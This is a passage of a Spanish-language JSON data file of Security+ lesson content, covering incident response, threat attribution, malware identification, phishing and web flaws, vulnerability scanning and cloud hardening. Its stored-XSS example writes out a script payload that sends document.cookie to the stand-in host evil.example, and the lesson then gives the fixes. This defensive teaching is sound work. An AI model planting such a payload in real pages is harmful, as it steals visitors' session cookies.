      "Esta lección cubre triaje EDR y respuesta a manipulación, decisiones NAC y de acceso a red, ajuste DLP, ciclo de vida de identidad y acceso privilegiado, y la disciplina de automatización que evita que SOAR se vuelva máquina de caídas."
    ]
  },
  "secplus-ir-scenarios": {
    "cheatSheet": [
      [
        "Primer movimiento",
        "Declarar, delimitar, comunicaciones fuera de banda — luego actuar"
      ],
      [
        "Orden de volatilidad",
        "RAM/estado de red → disco → registros"
      ],
      [
        "Cadena de custodia",
        "Manipuladores documentados; sin carpetas compartidas"
      ],
      [
        "Retención legal",
        "Suspende purgas; la expoliación es peor que la brecha"
      ],
      [
        "Orden ransomware",
        "Contener → erradicar (preservar evidencia) → restaurar"
      ],
      [
        "Orden de restauración",
        "Identidad/infra primero, luego apps del negocio"
      ],
      [
        "Contención cloud",
        "Revocar sesiones/claves, denegar-todo, instantánea"
      ],
      [
        "Sala de guerra",
        "Un comandante, roles definidos, escriba, observadores solo-escucha"
      ],
      [
        "Comunicaciones externas",
        "Declaración de espera vía legal; nunca negar sin verificar"
      ],
      [
        "Notificación",
        "Reloj desde el descubrimiento; en paralelo a la investigación"
      ],
      [
        "Valor del ejercicio de mesa",
        "Prueba personas y plan: comunicaciones, roles, autoridades"
      ],
      [
        "Lecciones aprendidas",
        "Sin culpa, dueño + fecha + verificación por elemento"
      ],
      [
        "Métricas IR",
        "MTTD/MTTR hasta recuperación completa; causas repetidas"
      ],
      [
        "Preparación forense",
        "Registro centralizado probado antes de necesitarlo"
      ]
    ],
    "examples": [
      {
        "code": "Preparación        EDR desplegado, plan IR, lista de contactos\nDetección/Análisis Alerta SIEM: renombrados masivos en FS01\nContención         aislar FS01, desactivar cuenta comprometida\nErradicación       retirar malware, cerrar exposición RDP\nRecuperación       restaurar desde copia fuera de línea, monitorear\nLecciones          MFA en RDP; actualizar playbook",
        "explanation": "SP 800-61r3 ahora mapea estas actividades a las funciones CSF 2.0, pero el orden de trabajo en un incidente es el mismo.",
        "title": "Fases NIST de respuesta a incidentes en un caso"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-61 Rev. 2: guía de manejo de incidentes de seguridad informática",
        "url": "https://csrc.nist.gov/pubs/sp/800/61/r2/final"
      },
      {
        "title": "NIST SP 800-86: guía para integrar técnicas forenses en respuesta a incidentes",
        "url": "https://csrc.nist.gov/pubs/sp/800/86/final"
      },
      {
        "title": "CISA — avisos de ciberseguridad",
        "url": "https://www.cisa.gov/news-events/cybersecurity-advisories"
      }
    ],
    "learn": [
      {
        "body": [
          "El primer movimiento en cualquier incidente es delimitar: cuántos, hasta dónde, paciente cero, el vector. Reinstalar antes de delimitar destruye evidencia sin detener la propagación — reinstalarás las mismas máquinas dos veces. Declara el incidente, reúne al equipo, establece comunicaciones fuera de banda, luego actúa.",
          "El manejo de evidencia empieza en el minuto uno: captura datos volátiles en orden de volatilidad — memoria y estado de red antes que disco — porque un rootkit vive en RAM y una caja apagada es callejón sin salida. Hash al adquirir, documenta cada manipulador y mantén imágenes fuera de carpetas compartidas: la cadena de custodia hace admisible la evidencia.",
          "Forense y negocio no son enemigos cuando el plan precede al incidente: imagen de la laptop del director financiero, entrega una de préstamo y la presentación ocurre a tiempo. Las retenciones legales superan calendarios de retención — purgas automatizadas durante una investigación son expoliación."
        ],
        "heading": "Delimita primero, preserva al avanzar"
      },
      {
        "body": [
          "La contención detiene la hemorragia: aísla hosts afectados ahora, pero no apagues aún — la evidencia en memoria muere con la energía. La contención a corto plazo compra tiempo; la de largo plazo son correcciones endurecidas operando. La erradicación debe verificarse antes de la recuperación, o restauras en la misma vulnerabilidad.",
          "La contención cloud apunta a la identidad, no a hosts: revoca sesiones y claves, adjunta políticas denegar-todo, instantáneas de recursos para forense antes de terminar nada. Instintos locales aplicados a cloud pierden el verdadero plano de control.",
          "El orden de operaciones ransomware es fijo: contener, preservar evidencia durante la erradicación, luego restaurar desde copias conocidas buenas en la secuencia correcta — identidad e infraestructura central antes que apps del negocio. Pagar el rescate y restaurar temprano son decisiones de negocio y legales, nunca atajos técnicos."
        ],
        "heading": "Contén según el entorno en que estás"
      },
      {
        "body": [
          "Los incidentes se gestionan, no se reúnen: un comandante de incidente, roles definidos — operaciones, comunicaciones, enlace legal, escriba — y observadores en canal solo-escucha. La cronología del escriba es el registro legal, la evidencia de notificación y el insumo de lecciones; escribir es el trabajo real.",
          "La comunicación externa corre por legal con declaración de espera: reconoce pronto la investigación, nunca niegues lo no verificado. Los relojes de notificación de brecha empiezan al descubrir y no esperan investigación completa.",
          "Lecciones aprendidas es una fase, no una reunión: sin culpa por regla, enfocada en sistemas no personas, y cada recomendación obtiene dueño, plazo y verificación. El mismo vector triunfando dos veces significa que la revisión falló — síguelo."
        ],
        "heading": "Comanda, comunica y aprende de verdad"
      }
    ],
    "overview": [
      "La respuesta a incidentes es el dominio más duro del examen porque es la fase más dura del trabajo: decisiones con información incompleta, un reloj corriendo y partes interesadas tirando en direcciones opuestas. Los escenarios de esta lección recorren el ciclo de vida NIST completo — preparación a lecciones aprendidas — tal como realmente se despliega, incluidas las partes que nadie pone en el playbook: el CEO que quiere chatear con los atacantes, la llamada de 40 personas donde nada se decide, el escriba que deja de tomar notas.",
      "Esta lección cubre delimitar antes de actuar, manejo de evidencia y cadena de custodia, estrategias de contención incluida cloud, la tensión forense contra negocio, deberes legales y de notificación, estructura de comando y el trabajo post-incidente que decide si vuelve a pasar."
    ]
  },
  "secplus-threat-scenarios": {
    "cheatSheet": [
      [
        "Señales de atribución",
        "Permanencia + herramientas + objetivos"
      ],
      [
        "APT contra ransomware",
        "Robo lento y silencioso contra extorsión ruidosa y rápida"
      ],
      [
        "Pista interna",
        "Registros de acceso, no malware"
      ],
      [
        "Regla del camino más fácil",
        "Los atacantes toman el vector más barato"
      ],
      [
        "Defensa BEC",
        "Verificar fuera de banda datos de pago cambiados"
      ],
      [
        "Acceso de proveedor",
        "Justo a tiempo, acotado, con vencimiento — nunca permanente"
      ],
      [
        "Cadena de suministro",
        "Contener acceso del proveedor, verificar fuera de banda"
      ],
      [
        "LOLBins",
        "Sin binario = detección conductual"
      ],
      [
        "Corredores de acceso",
        "Defender acceso inicial, no solo ransomware"
      ],
      [
        "Blanco del smishing",
        "La persona; respuesta a toda la flota"
      ],
      [
        "Respuesta typosquat",
        "Retiro + restablecimientos + aviso + variantes"
      ],
      [
        "Redes de fusión",
        "Aislar hasta cumplir líneas base"
      ]
    ],
    "examples": [
      {
        "code": "Señales                                             Ataque\n--------------------------------------------------  ----------------------\nMuchas cuentas, una contraseña común cada una       Password spraying\nPares usuario/clave brechados probados en tu sitio  Credential stuffing\nVisitante sigue a alguien por puerta con credencial Piggybacking/tailgating\nSitio legítimo de industria blanco comprometido     Watering hole\nSMS pidiendo «verificar tu cuenta bancaria»         Smishing",
        "explanation": "La mayoría de preguntas de escenario describen síntomas. Aprende la señal distintiva de cada ataque, como una contraseña en muchas cuentas para spraying.",
        "title": "Nombra el ataque por sus señales"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — grupos",
        "url": "https://attack.mitre.org/groups/"
      },
      {
        "title": "MITRE ATT&CK — campañas",
        "url": "https://attack.mitre.org/campaigns/"
      },
      {
        "title": "The DFIR Report",
        "url": "https://thedfirreport.com/"
      }
    ],
    "learn": [
      {
        "body": [
          "La atribución parte de tres señales: cuánto se quedaron, qué tan sofisticadas eran sus herramientas y qué querían. Once meses de robo lento de propiedad intelectual con herramientas personalizadas y sin nota de rescate es espionaje; doble extorsión ruidosa y rápida es e-crime. Ambos pueden golpear la misma semana y seguir siendo actores distintos — el calendario es la señal de atribución más débil que existe.",
          "Los internos dejan registros de acceso en vez de malware: credenciales autorizadas a horas raras, datos tocados sin proyecto correspondiente, ningún correo de phishing que encontrar. Cuando el rastro técnico está vacío pero no el de acceso, prueba el vector humano antes que el técnico.",
          "Los hacktivistas quieren audiencia, no activos: la desfiguración es ruidosa por diseño. Las bandas de ransomware quieren dinero rápido. Los Estados-nación quieren persistencia y silencio. Ajusta la respuesta al motivo — un grafiti no necesita respuesta completa de brecha de datos, y un wiper no negocia."
        ],
        "heading": "Atribución: permanencia, herramientas y objetivos"
      },
      {
        "body": [
          "Los atacantes toman el camino más fácil: RDP expuesto con credenciales débiles no necesita phishing, buzón de proveedor secuestrado no necesita exploit, USB etiquetado en el estacionamiento no necesita zero-day. Forense debe identificar el vector real, porque corregir el equivocado deja abierta la puerta real.",
          "Las relaciones de confianza son superficie de ataque: VPN de proveedores, concesiones OAuth, canales de actualización compartidos. La corrección estructural siempre es la misma — reemplazar confianza permanente con acceso temporal, acotado y con vencimiento. Un proveedor que necesita soporte recibe acceso justo a tiempo, no túnel permanente.",
          "Técnicas living-off-the-land (PowerShell, WMI, servicios cloud legítimos) derrotan defensas por archivos al no tener archivo que encontrar. Cuando la evidencia no muestra binario, la detección pasa a conducta: registro de líneas de comando, árboles de procesos y detección de anomalías."
        ],
        "heading": "Acceso inicial: encuentra la puerta real"
      },
      {
        "body": [
          "Los ataques modernos son cadenas de suministro: corredores de acceso inicial venden puntos de apoyo, afiliados despliegan ransomware, y ambos pueden nunca encontrarse. Defender solo la fase ransomware pierde el modelo de negocio — matar el acceso inicial (phishing, servicios expuestos, cuentas válidas) mata de hambre toda la cadena.",
          "El compromiso de cadena de suministro invierte la confianza: la actualización firmada, la VPN del proveedor, el servicio gestionado. Cuando varios clientes caen el mismo día con un proveedor común, contén primero el acceso del proveedor y verifica fuera de banda — el canal comprometido no puede ser el canal de verificación.",
          "Fusiones, adquisiciones y conexiones «temporales» son vectores de ataque con papeles: redes adquiridas sin tus líneas base deben quedar aisladas tras controles estrictos hasta cumplir tus estándares. Conexiones planas «temporales» se vuelven permanentes sin ninguno de tus controles."
        ],
        "heading": "Ecosistemas, no lobos solitarios"
      }
    ],
    "overview": [
      "Las amenazas no llegan etiquetadas. Los escenarios de esta lección son las decisiones que un defensor realmente toma cuando la evidencia es parcial: dos incidentes la misma semana — ¿un actor o dos? Credenciales usadas desde IP extranjera sin malware a la vista — ¿qué vector persigues? La actualización de un proveedor confiable se vuelve maliciosa de la noche a la mañana. La atribución equivocada manda la respuesta por el camino equivocado, y el vector equivocado deja abierta la puerta real.",
      "Esta lección cubre perfilado de actores (APT contra e-crime contra interno contra hacktivista), identificación de acceso inicial (servicios expuestos, relaciones de confianza, medios físicos, cadena de suministro) y las correcciones estructurales que eliminan clases enteras de ataque — segmentación de red para proveedores, MFA para acceso remoto y la disciplina de nunca fusionar incidentes solo por calendario."
    ]
  },
  "secplus-malware-scenarios": {
    "cheatSheet": [
      [
        "Gusano",
        "Se autopropaga: contener en capa de red"
      ],
      [
        "Sin archivo",
        "Solo RAM: forense de memoria + EDR conductual"
      ],
      [
        "Pista RAT",
        "Conducta interactiva = operador vivo"
      ],
      [
        "Rootkit",
        "El sistema miente: arrancar desde medio conocido bueno"
      ],
      [
        "Doble extorsión",
        "Datos robados primero: pagar no compra nada"
      ],
      [
        "Wiper contra ransomware",
        "Sin canal de comunicación = destrucción"
      ],
      [
        "Reinfección",
        "Vector aún vivo: matarlo primero"
      ],
      [
        "Keylogger en terminal compartido",
        "Cada credencial tecleada quemada"
      ],
      [
        "Blanco copias",
        "Air-gapped/inmutable, credenciales separadas"
      ],
      [
        "Polimórfico",
        "Juzga conducta, no bytes"
      ],
      [
        "Descifrador público",
        "Revisa No More Ransom antes de pagar"
      ],
      [
        "Compromiso IoT",
        "Segmentar: VLAN dedicada, tráfico mínimo"
      ]
    ],
    "examples": [
      {
        "code": "Conducta                                          Tipo\n------------------------------------------------  -----------\nSe propaga solo por la red                        Gusano\nParece app útil, oculta carga útil                Troyano\nCifra archivos, exige pago                        Ransomware\nCorre solo si se cumple una condición             Bomba lógica\nSe oculta y da acceso admin persistente           Rootkit\nRegistra tecleos                                  Keylogger",
        "explanation": "La autopropagación sin acción de usuario es la diferencia clave entre gusano y virus.",
        "title": "Tipos de malware por conducta"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — software",
        "url": "https://attack.mitre.org/software/"
      },
      {
        "title": "MalwareBazaar — abuse.ch",
        "url": "https://bazaar.abuse.ch/"
      },
      {
        "title": "CISA — guía Stop Ransomware",
        "url": "https://www.cisa.gov/stopransomware/ransomware-guide"
      }
    ],
    "learn": [
      {
        "body": [
          "Autopropagación sin acción de usuario es un gusano: la respuesta es acción de red (segmentación) antes que acción de host, porque limpiar hosts en red plana solo los reinfecta. Conducta maliciosa sin archivo en disco es sin archivo: antivirus por firmas no tiene nada que hallar, la respuesta es forense de memoria más EDR conductual.",
          "Conducta interactiva — ventanas que se mueven, archivos explorados en orden raro — significa RAT con operador vivo, no malware automatizado. Aislamiento más captura de memoria, y cada credencial tecleada en ese host está quemada. Cepas polimórficas que cambian en cada infección derrotan firmas estáticas por diseño: juzga lo que el código hace, no cómo se ve.",
          "Persistencia bajo el sistema (firmware, bootkits) sobrevive cada reinstalación: cuando la limpieza falla repetidamente, la corrección es reflasheo desde medio confiable o reemplazo de hardware. Herramientas corriendo en sistema comprometido pueden mentir — la confianza debe venir de fuera del entorno comprometido."
        ],
        "heading": "Identifica por conducta, no por firmas"
      },
      {
        "body": [
          "Doble extorsión derrota la defensa «tenemos copias»: los datos fueron robados antes de cifrarse, y pagar no los desroba. La respuesta es restaurar más proceso legal y de notificación — nunca pago como plan. Billetera sin mecanismo de identificación ni canal de comunicación es wiper disfrazado: no hay vía de recuperación, no pagues.",
          "El ransomware caza copias primero: servidor de copias unido al dominio y alcanzable es solo otro blanco. «Fuera de línea» debe significar realmente aislado — air-gapped o inmutable, credenciales separadas. Y revisa descifradores públicos antes de pagar o reconstruir; descifrado gratis y probado vence a ambos.",
          "Pagar te marca como dispuesto a pagar y financia el próximo ataque. Negociación directa de ejecutivos crea exposición legal (riesgo de sanciones) y peores términos — enruta todo contacto por consejo legal y la firma IR."
        ],
        "heading": "Ransomware: la realidad de la extorsión"
      },
      {
        "body": [
          "Vectores compartidos necesitan respuestas en toda la flota: keylogger en terminal compartido quema cada credencial tecleada ahí; adware incluido en toda la flota es incidente de exfiltración de datos, no ticket de molestia. Delimita la respuesta al radio de impacto, no a la máquina única.",
          "Reinfección significa vector aún vivo: USB compartido con carga autorun, instalador troyanizado aún en uso. Limpia el vector antes que los hosts — trapear con la llave abierta solo inunda otra vez. Y sincroniza tus defensas con el momento adversario: ataques de fin de semana festivo suponen equipos esqueleto.",
          "Dispositivos sin parche y no gestionados (cámaras IoT, terminales legacy) se vuelven infraestructura de atacante: cuando el firmware no puede corregirse, la segmentación es el control compensatorio. Aíslalos en VLAN dedicadas con solo tráfico requerido permitido."
        ],
        "heading": "Contención por tipo de malware"
      }
    ],
    "overview": [
      "El malware se anuncia por conducta, no por nombre. Los escenarios de esta lección son las identificaciones que un analista realmente hace: un gusano que no necesita usuario, un RAT con humano detrás, un rootkit que hace mentir cada herramienta, ransomware que ya robó los datos antes de cifrar. La identificación correcta impulsa la respuesta correcta — y la equivocada desperdicia la respuesta en la capa equivocada.",
      "Esta lección cubre identificación de malware por conducta (gusanos, sin archivo, RAT, rootkits, keyloggers, troyanos, spyware), variantes de ransomware y la realidad de doble extorsión, persistencia bajo el sistema operativo y las decisiones de contención que cada tipo exige — segmentación de red para gusanos, forense de memoria para sin archivo, reconstrucción desde oro para rootkits."
    ]
  },
  "secplus-social-web-scenarios": {
    "cheatSheet": [
      [
        "Spear/whaling",
        "Verificar por canal confiable, nunca el mensaje"
      ],
      [
        "Pretexto",
        "Hechos públicos ≠ autenticación"
      ],
      [
        "Códigos MFA",
        "Nunca dichos en voz alta, jamás"
      ],
      [
        "Silencio del gestor de contraseñas",
        "Señal de phishing: cierra la pestaña"
      ],
      [
        "Spraying",
        "MFA + limitación conductual, no bloqueos"
      ],
      [
        "Enumeración",
        "Errores ambiguos + limitación"
      ],
      [
        "XSS almacenado",
        "Codificar salida + cookies HttpOnly"
      ],
      [
        "IDOR",
        "Revisión de propiedad del lado servidor en cada recuperación"
      ],
      [
        "XXE/SSRF",
        "Desactivar entidades externas"
      ],
      [
        "Condición de carrera",
        "Atomicidad del lado servidor"
      ],
      [
        "Subidas",
        "Validación de contenido, fuera de raíz web"
      ],
      [
        "CSRF",
        "POST + tokens anti-CSRF en mutaciones"
      ]
    ],
    "examples": [
      {
        "code": "Comentario guardado:  <script>fetch('//evil.example/c?'+document.cookie)</script>\nEl navegador de cada visitante lo corre y envía su cookie.\n\nCorrecciones:\n- Codificar salida: &lt;script&gt; se muestra, no corre\n- Content-Security-Policy: script-src 'self'\n- Banderas de cookie de sesión: HttpOnly; Secure; SameSite=Lax",
        "explanation": "XSS almacenado corre para todos los que ven la página. Codificación de salida es la corrección principal; CSP y HttpOnly limitan daño si uno pasa.",
        "title": "XSS almacenado y su corrección"
      }
    ],
    "further_reading": [
      {
        "title": "OWASP Top 10",
        "url": "https://owasp.org/www-project-top-ten/"
      },
      {
        "title": "Serie OWASP Cheat Sheet",
        "url": "https://cheatsheetseries.owasp.org/"
      },
      {
        "title": "Anti-Phishing Working Group",
        "url": "https://apwg.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "Cada ataque social fabrica confianza más urgencia: los detalles exactos de la reunión del consejo en el phishing, el ID de empleado recitado a soporte, el «departamento de fraude» exigiendo transferencia instantánea. La defensa siempre es el mismo movimiento — terminar el contacto y restablecerlo por canal que el atacante no controle.",
          "Hechos públicos no son autenticación: nombres, ID y nombres de gerentes de LinkedIn hacen convincente el pretexto pero no prueban nada. La verificación de soporte debe apoyarse en secretos o devoluciones de llamada a números en archivo. Y algunas reglas deben ser absolutas: códigos MFA nunca se dicen en voz alta, a nadie, por ninguna razón.",
          "Los gestores de contraseñas son detectores de phishing: negativa a autocompletar en dominio parecido es la señal. Enseña al personal que el silencio del gestor más una URL ligeramente mal es todo el veredicto — sin más investigación antes de cerrar la pestaña."
        ],
        "heading": "Confianza fabricada: verifica fuera de banda"
      },
      {
        "body": [
          "Password spraying queda bajo umbrales de bloqueo por diseño — pocos intentos por usuario en miles de usuarios. Bloqueos de cuenta no lo atraparán; MFA más limitación conductual sí. Y toda cuenta autenticada durante la ventana de spraying se trata como comprometida.",
          "Mensajes de error distintos («usuario no encontrado» contra «contraseña incorrecta») son oráculos de enumeración de cuentas que alimentan phishing dirigido. El patrón seguro es respuestas ambiguas («si existe una cuenta, le enviamos correo») más limitación — servicial a usuarios, inútil a atacantes.",
          "Credential stuffing usa contraseñas reales de otras brechas: la defensa es MFA más monitoreo de corpus de brechas, porque las contraseñas son correctas y los bloqueos no salvarán credenciales reutilizadas."
        ],
        "heading": "Ataques a credenciales: más allá de bloqueos"
      },
      {
        "body": [
          "Inyección es falla de frontera código/datos: SQL concatenado, entrada reflejada, contenido de ticket sin escapar. Correcciones estructurales son consultas parametrizadas y codificación de salida — listas negras y escape son saltables. Los WAF son reductores de velocidad, no correcciones.",
          "Fallas de autorización (IDOR, revisiones de función faltantes) son los incidentes «conectado pero mirando datos ajenos» más comunes: cada recuperación de objeto debe verificar propiedad del lado servidor. Nunca confíes en el parámetro, el campo oculto o el cliente.",
          "Acciones que cambian estado deben ser POST con tokens anti-CSRF, subidas validadas por contenido y guardadas fuera de raíz web, y parsers XML no deben resolver entidades externas. Cada una es falla de valores seguros por defecto — la corrección hace la conducta segura el defecto, no decisión caso por caso."
        ],
        "heading": "Fallas de aplicación como incidentes"
      }
    ],
    "overview": [
      "El humano y la aplicación son los dos blancos más blandos, y los atacantes trabajan ambos. Los escenarios de esta lección son los juicios que los defensores realmente hacen: un correo perfectamente personalizado a la directora financiera, una llamada a soporte armada con hechos de LinkedIn, un formulario de inicio que responde «usuario no encontrado» un poco demasiado servicialmente, un cupón que se aplica dos veces con doble clic. Cada uno empareja la técnica social con el control técnico que la derrota.",
      "Esta lección cubre variantes de phishing (spear, whaling, vishing, smishing, quishing), pretexto y verificación en soporte, ataques a credenciales (spraying, stuffing, enumeración) y las fallas de aplicación clase OWASP como escenarios de incidente — inyección, XSS, IDOR, XXE, SSRF, condiciones de carrera y subidas inseguras — con las correcciones estructurales de cada una."
    ]
  },
  "secplus-vuln-scenarios": {
    "cheatSheet": [
      [
        "Hallazgos de banner",
        "Verificar con escaneo con credenciales"
      ],
      [
        "Credenciales de escaneo muertas",
        "Resultados inválidos: corregir credenciales, re-correr"
      ],
      [
        "CVSS contra riesgo",
        "Severidad ≠ exposición; KEV desempata"
      ],
      [
        "Zero-day",
        "Controles compensatorios ahora, parche al salir"
      ],
      [
        "Sin parche",
        "Segmento + lista blanca + excepción fechada"
      ],
      [
        "Shadow IT",
        "Cuarentena, identificar, incorporar o retirar"
      ],
      [
        "Divulgación",
        "Acusar recibo, validar, corregir, acreditar"
      ],
      [
        "Aceptación de riesgo",
        "Escrita, firmada, limitada en tiempo"
      ],
      [
        "DNS colgante",
        "Borrar registros muertos; auditar continuamente"
      ],
      [
        "Secretos codificados",
        "Rotar + auditar uso + escaneo CI"
      ],
      [
        "Bucket público + GET",
        "Exposición + acceso = brecha"
      ],
      [
        "Métricas de vulnerabilidades",
        "MTTR de críticos expuestos, envejecimiento"
      ]
    ],
    "examples": [
      {
        "code": "Escáner: 'Apache 2.4.49 path traversal (CVE-2021-41773)' en 10.0.3.7\nRevisar: curl -sI http://10.0.3.7 | grep Server\n         Server: nginx/1.24.0\nResultado: falso positivo (producto equivocado); documentar y ajustar el plug-in",
        "explanation": "Verifica antes de escalar. Registrar falsos positivos y por qué detiene que el mismo hallazgo consuma tiempo cada mes.",
        "title": "Validar un hallazgo del escáner"
      }
    ],
    "further_reading": [
      {
        "title": "National Vulnerability Database",
        "url": "https://nvd.nist.gov/"
      },
      {
        "title": "FIRST — Common Vulnerability Scoring System",
        "url": "https://www.first.org/cvss/"
      },
      {
        "title": "FIRST — Exploit Prediction Scoring System (EPSS)",
        "url": "https://www.first.org/epss/"
      }
    ],
    "learn": [
      {
        "body": [
          "Escaneos no autenticados adivinan desde banners; con credenciales verifican desde gestores de paquetes. Tratar 4.000 coincidencias de banner como hallazgos quema el trimestre en fantasmas — verifica el método de detección antes de reabrir el trabajo. Y un escaneo cuyas credenciales vencieron a mitad es peor que ningún escaneo: reporta confianza que no tiene.",
          "Plug-ins viejos marcan sistemas parcheados; detección de versión lee mal correcciones retroportadas. La disciplina es reproducir el hallazgo con datos actuales y con credenciales antes de programar el trabajo. Re-parchear un sistema parcheado es desperdicio puro.",
          "El descubrimiento es parte del escaneo: 60 dispositivos desconocidos en un escaneo significa shadow IT, y activos desconocidos son activos sin parche. Cuarentena primero a una VLAN de descubrimiento, identifica dueños, luego incorpora o retira."
        ],
        "heading": "Los escaneos mienten: verifica antes de parchear"
      },
      {
        "body": [
          "CVSS mide la vulnerabilidad; el riesgo la mide en tu entorno. Un 7,5 expuesto a Internet con exploit público supera un 9,8 aislado — exposición más explotabilidad vence el número. Elementos en lista KEV y cercanía a joyas de la corona desempatan.",
          "Zero-days invierten el orden: cuando no hay parche, controles compensatorios se vuelven el parche — restringir interfaces de gestión, desplegar firmas IPS, aumentar monitoreo — luego parchear la hora en que salga. Esperar al proveedor sin protección no es estrategia.",
          "Sistemas sin parche (dispositivos médicos, equipo industrial en fin de vida) reciben trato estándar siempre: segmento dedicado, solo tráfico en lista blanca, monitoreo y excepción de riesgo documentada con fecha de revisión. «Lo reemplazaremos algún día» no es control."
        ],
        "heading": "Riesgo, no solo severidad"
      },
      {
        "body": [
          "Divulgación coordinada es contrato: acusa recibo pronto, valida, corrige dentro de la ventana, acredita al investigador. Ignorar a un reportero de buena fe convierte un aliado en divulgación completa — y pública. Trata reportes externos como pruebas de penetración gratis.",
          "Aceptación de riesgo es decisión con papeles y vencimiento: escrita, firmada al nivel de autoridad correcto, con controles compensatorios y fecha de revisión. Ignorar en silencio no es aceptación — es negligencia con mejor marca.",
          "Mide resultados, no actividad: tiempo medio de remediación de críticos expuestos, envejecimiento de excepciones, hallazgos repetidos. Cuando conteos de tickets cerrados se ven geniales mientras MTTR sube, el programa optimiza victorias fáciles — reancla el reporte a gerencia en métricas ponderadas por riesgo."
        ],
        "heading": "Divulgación, recompensas y medición honesta"
      }
    ],
    "overview": [
      "La gestión de vulnerabilidades es donde la seguridad se encuentra con el calendario: cada parche compite con disponibilidad, cada escaneo miente un poco y cada «crítico» necesita contexto. Los escenarios de esta lección son las decisiones que un ingeniero de seguridad realmente toma — cuál de 4.000 hallazgos es real, qué hacer cuando no hay parche, cómo responder a un investigador y cómo saber si el programa realmente funciona.",
      "Esta lección cubre interpretación de escaneos (falsos positivos, con credenciales contra no autenticado, integridad del escaneo), priorización por riesgo (CVSS contra exposición contra explotabilidad, KEV), respuesta a zero-day y sistemas sin parche con controles compensatorios, divulgación coordinada y bug bounties, y las métricas que prueban que un programa de vulnerabilidades funciona."
    ]
  },
  "secplus-cloud-scenarios": {
    "cheatSheet": [
      [
        "Responsabilidad compartida",
        "Proveedor: plataforma; tú: configuración, identidad, datos"
      ],
      [
        "Causa de brecha cloud n.º 1",
        "Mala configuración, no zero-days"
      ],
      [
        "Deriva IaC",
        "Reconciliar hotfixes en código"
      ],
      [
        "IAM serverless",
        "Privilegio mínimo por función"
      ],
      [
        "Contenedores",
        "No-root, base mínima, imágenes firmadas"
      ],
      [
        "CI Kubernetes",
        "Roles acotados a namespace, sin cluster-admin"
      ],
      [
        "Servicio de metadatos",
        "IMDSv2 (token) vence IMDSv1"
      ],
      [
        "Cloud en la sombra",
        "Sin registro, sin SSO = riesgo invisible"
      ],
      [
        "Política de confianza *",
        "Puerta abierta — acotar a principales nombrados"
      ],
      [
        "Tercero entre cuentas",
        "ID externo detiene confused deputy"
      ],
      [
        "Copias",
        "Cuenta separada + inmutabilidad Object Lock"
      ],
      [
        "Residencia",
        "Contratos deciden región, no latencia"
      ]
    ],
    "examples": [
      {
        "code": "aws s3api put-public-access-block --bucket reports-prod \\\n  --public-access-block-configuration \\\n  BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true\naws s3api get-bucket-policy-status --bucket reports-prod\n  { \"PolicyStatus\": { \"IsPublic\": false } }",
        "explanation": "Block Public Access supera ACL y políticas que expondrían el bucket. Buckets nuevos lo tienen por defecto; actívalo también a nivel de cuenta.",
        "title": "Corregir un bucket S3 público"
      }
    ],
    "further_reading": [
      {
        "title": "AWS Well-Architected Framework",
        "url": "https://docs.aws.amazon.com/wellarchitected/latest/userguide/"
      },
      {
        "title": "Microsoft Cloud Adoption Framework",
        "url": "https://learn.microsoft.com/en-us/azure/cloud-adoption-framework/"
      },
      {
        "title": "Cloud Security Alliance — Cloud Controls Matrix",
        "url": "https://cloudsecurityalliance.org/research/cloud-controls-matrix"
      }
    ],
    "learn": [
      {
        "body": [
          "Responsabilidad compartida es frontera, no borrón: el proveedor asegura hipervisor, edificio y servicio gestionado — tú aseguras tus configuraciones, identidades, datos y código. Casi cada brecha cloud titular es mala configuración del lado del cliente: bucket público, grupo de seguridad abierto, clave cometida.",
          "Guardarraíles vencen guía: SCP, políticas de organización y revisiones CI hacen el camino seguro el defecto. Confiar en que cada ingeniero recuerde cada ajuste es como ocurren 300 grupos de seguridad abiertos. Denegar por defecto y remediación automatizada convierten política en física.",
          "Cloud en la sombra es enemiga del modelo: cargas en cuentas personales no tienen registro, SSO ni desaprovisionamiento. Tráelas bajo la organización o apágalas — infraestructura invisible es infraestructura desprotegida."
        ],
        "heading": "Tu mitad del modelo compartido"
      },
      {
        "body": [
          "Infraestructura como código solo funciona si el código es la verdad: hotfixes que saltan el pipeline se vuelven deriva permanente, y el próximo despliegue sorprende a todos. Reconcilia cada cambio en código, escanéalo antes de aplicar y trata la salida del plan como revisión de seguridad.",
          "Contenedores y serverless intercambian servidores por cadenas de suministro: imágenes base mínimas, artefactos firmados, runtimes no-root y roles IAM por función. Efímero no significa invisible — escanea funciones como cualquier código y acota roles a las API exactas llamadas.",
          "Kubernetes concentra privilegio: cluster-admin para un bot CI es toma permanente esperando token filtrado. Roles acotados a namespace, políticas de admisión e imágenes firmadas evitan que el orquestador se vuelva del atacante."
        ],
        "heading": "IaC, contenedores y disciplina efímera"
      },
      {
        "body": [
          "Identidad cloud es el nuevo perímetro: políticas de confianza comodín, usuarios IAM viejos y registro de auditoría desactivado son equivalentes cloud de puertas abiertas. Acota confianzas a principales nombrados, desaprovisiona en eventos de RR. HH. y nunca cortes registro para ahorrar dinero.",
          "No puedes proteger lo que no puedes enumerar: multi-cloud sin inventario agregado y etiquetado consistente son tres puntos ciegos. Un CSPM o CMDB con etiquetado impuesto convierte dispersión en algo que realmente puedes defender.",
          "Residencia de datos la deciden contratos y reguladores, no latencia: cuando el acuerdo dice UE, la elección de región es cumplimiento. El cifrado no supera la residencia — a la ley le importa dónde duermen los bits."
        ],
        "heading": "Identidad, visibilidad y residencia"
      }
    ],
    "overview": [
      "La seguridad en la nube es la disciplina de controlar lo que ya no posees: el proveedor posee el hipervisor y el edificio, tú posees todo lo que configuras — y la mala configuración es la causa de brecha número uno. Los escenarios de esta lección son las decisiones que los ingenieros cloud realmente toman — el bucket público con descargas anónimas, el estado Terraform desviado, la función serverless con rol admin, la región única que no es plan DR.",
      "Esta lección cubre responsabilidad compartida en la práctica, disciplina IaC, endurecimiento de contenedores y Kubernetes, identidad en la nube, visibilidad multi-cloud y residencia de datos. Si los mazos de trivia te enseñaron el vocabulario, estos escenarios te enseñan los reflejos."
    ]
  },
  "secplus-netarch-scenarios": {
    "cheatSheet": [
      [
        "/16 plano",
        "Un solo dominio de falla: segmentar"
      ],
      [
        "Acceso de proveedor",
        "ZTNA por aplicación, limitado en el tiempo"
      ],
      [
        "Credenciales VPN robadas por phishing",
        "Migrar a ZTNA + postura"
      ],
      [
